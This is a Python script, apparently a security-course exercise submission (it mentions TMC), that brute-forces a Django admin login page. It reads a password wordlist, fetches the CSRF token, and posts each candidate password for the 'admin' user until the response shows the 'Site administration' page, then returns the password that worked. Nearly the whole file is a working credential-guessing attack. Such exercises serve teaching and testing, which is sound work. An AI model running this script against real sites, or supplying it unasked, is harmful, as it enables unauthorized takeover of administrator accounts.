import sys
import requests
import bs4 as bs
import re

def extract_token(response):
	soup = bs.BeautifulSoup(response.text, 'html.parser')
	for i in soup.form.findChildren('input'):
		if i.get('name') == 'csrfmiddlewaretoken':
			return i.get('value')
	return None
	

def isloggedin(response):
	soup = bs.BeautifulSoup(response.text, 'html.parser')
	return soup.title.text.startswith('Site administration')


def test_password(address, candidates):

	s = requests.Session()
	r1 = s.get(address+'/admin/login/?next=/admin/')
	csrfC = list(re.split(r'[=;]',r1.headers['Set-Cookie'] ))
	
    
	csrfT = extract_token(r1)
	login_data = dict(username='admin', password='', csrfmiddlewaretoken=csrfT, next='/admin/')
	for p in candidates:
		login_data['password'] = p
		r2 = s.post(address+'/admin/login/?next=/admin/', data=login_data)
		
		print(r2.text)

		if isloggedin(r2):
			return p
			

	
	return None



def main(argv):
	address = sys.argv[1]
	fname = sys.argv[2]
	candidates = [p.strip() for p in open(fname)]
	print(test_password(address, candidates))


# This makes sure the main function is not called immediatedly
# when TMC imports this module
if __name__ == "__main__": 
	if len(sys.argv) != 3:
		print('usage: python %s address filename' % sys.argv[0])
	else:
		main(sys.argv)
